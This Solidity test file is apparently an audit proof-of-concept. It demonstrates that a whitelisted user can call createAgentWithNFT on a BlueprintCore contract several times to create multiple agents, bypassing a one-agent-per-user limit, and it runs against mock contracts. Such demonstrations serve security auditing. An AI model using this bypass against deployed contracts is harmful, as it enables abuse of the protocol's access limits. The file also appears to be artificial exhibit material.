// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L09_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setupProtocol() internal {
        // admin configures NFT contract and payment token (normal admin setup)
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _makeAgent(address who, bytes32 pid, uint256 tokenId) internal returns (bytes32 reqID) {
        vm.prank(who);
        reqID = blueprint.createAgentWithNFT(
            pid, "cHJvcG9zYWw=", address(0), "https://app.crestal.network", tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        address attacker = makeAddr("attacker");

        // owner promotes attacker to whitelist user (precondition of the claim)
        blueprint.addWhitelistAddress(attacker);

        // attacker owns NFT tokenIds 1 and 2 (normal use of createAgentWithNFT)
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        // first agent creation via createAgentWithNFT (bypasses whitelist entry point)
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _makeAgent(attacker, pid1, 1);
        assertTrue(req1 != 0, "first agent creation failed");

        // whitelist status should have become Pickup (one-agent-per-user), but does not
        assertTrue(
            uint256(blueprint.whitelistUsers(attacker)) != 2,
            "whitelist status was set to Pickup; no bypass"
        );

        // second agent creation with fresh projectId and tokenId 2: should be forbidden
        bytes32 pid2 = keccak256("project-2");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (pid2, "cHJvcG9zYWw=", address(0), "https://app.crestal.network", 2)
        );
        bool ok = _bypass("whitelistUserCreatesMultipleAgents", address(blueprint), data);
        assertTrue(ok, "second agent creation reverted; no bypass");

        // assert the forbidden effect: two distinct agents created, whitelist still Issued
        bytes32 req2 = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req2 != 0 && req2 != req1, "second agent was not created");
        assertTrue(
            uint256(blueprint.whitelistUsers(attacker)) == 1,
            "whitelist user still marked Issued after multiple agents"
        );
    }
}
